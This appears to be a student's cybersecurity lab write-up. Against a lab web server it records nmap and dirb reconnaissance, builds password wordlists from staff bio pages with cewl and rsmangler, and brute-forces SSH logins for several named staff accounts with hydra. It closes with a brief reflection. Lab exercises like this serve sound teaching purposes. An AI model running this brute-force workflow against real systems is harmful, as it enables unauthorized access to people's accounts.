# lab 5.1

DEL 1. Deliverable 1 screenshot that shots lookup and hostname
![image](https://user-images.githubusercontent.com/71150667/226805904-e248b1cc-b26b-4974-9d77-9a809e5ece64.png)

DEL 2. nmap service scan
`nmap -sV 10.0.5.21`


DEL 3.  Let's see if we can get a little more information on your website such as hidden directories.  Research the dirb command and run it against the webserver.  Turn off recursion.   Provide a screenshot of anything secret you've found.
![image](https://user-images.githubusercontent.com/71150667/226806160-b7aa542c-c4ab-4796-97a6-deb677eb8456.png)

## WORDLIST (MAKING WORDLIST VIA CEWL)

`cewl -d 1 -v http://10.0.5.21/bios/frodo -w frodoPass.txt` <br>
`cewl -d 1 -v http://10.0.5.21/bios/pippin -w pippinPass.txt` <br>
`cewl -d 1 -v http://10.0.5.21/bios/bilbo -w bilboPass.txt` <br>
`cewl -d 1 -v http://10.0.5.21/bios/samwise -w samwisePass.txt` <br>

**COMMAND BREAKDOWN** <br>
`-d 1`: This option specifies the depth of the spidering, which is set to 1 level deep. The tool will only extract words from the initial URL provided, and not follow any links it finds on the page. <br>
`-v`: This option enables verbose output, which means that the tool will provide additional information about its progress as it runs. <br>
`http://10.0.5.21/bios/frodo`: This is the URL of the target website that the tool will spider. <br>
`-w frodoPass.txt`: This option specifies the name of the output file where the generated wordlist will be saved. In this case, the file will be named `frodoPass.txt` 

## MANGLING THE WORDLIST (changes up the wordlist in various ways that are similar to passwords)

`rsmangler --file bilboPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output bilbo.mangled.txt`
`rsmangler --file frodoPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output frodo.mangled.txt`
`rsmangler --file pippinPassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output pippin.mangled.txt`
`rsmangler --file samwisePassSmall.txt -x 12 -m 9  -l -s -e -i -p -u  -a --output samwise.mangled.txt`

## wordcount

`wc -l *PassSmall.txt`
`wc -l *mangled.txt`

Deliverable 5.  For at least 3 shire staff, bypass authentication on the protected directory using the tool of your choice.  Provide screenshot(s) showing the tool execution and the guessed password. (Make sure you validate all of these work)
![image](https://user-images.githubusercontent.com/71150667/226807600-75fd629b-3d94-419a-95f5-a634116016a5.png)

## SSH HYDRA
`hydra -l bilbo.baggins -P bilbo.mangled.txt 10.0.5.21 -t 4 ssh` <br>

`hydra -l frodo.baggins -P frodo.mangled.txt 10.0.5.21 -t 4 ssh` <br>

`hydra -l peregrin.took -P pippin.mangled.txt 10.0.5.21 -t 4 ssh ` <br>

`hydra -l samwise.gamgee -P samwise.mangled.txt 10.0.5.21 -t 4 ssh` <br>




`ssh bilbo.baggins@10.0.5.21` <br>
`ssh frodo.baggins@10.0.5.21` <br>

`ssh peregrin.took@10.0.5.21`<br>

`ssh samwise.gamgee@10.0.5.21`<br>




# lab reflection
This lab was tough because I didnt know how to use hydra (password cracking=slow on vms) other than that it was cool to see a password cracker in action and work based off wordlists I made. 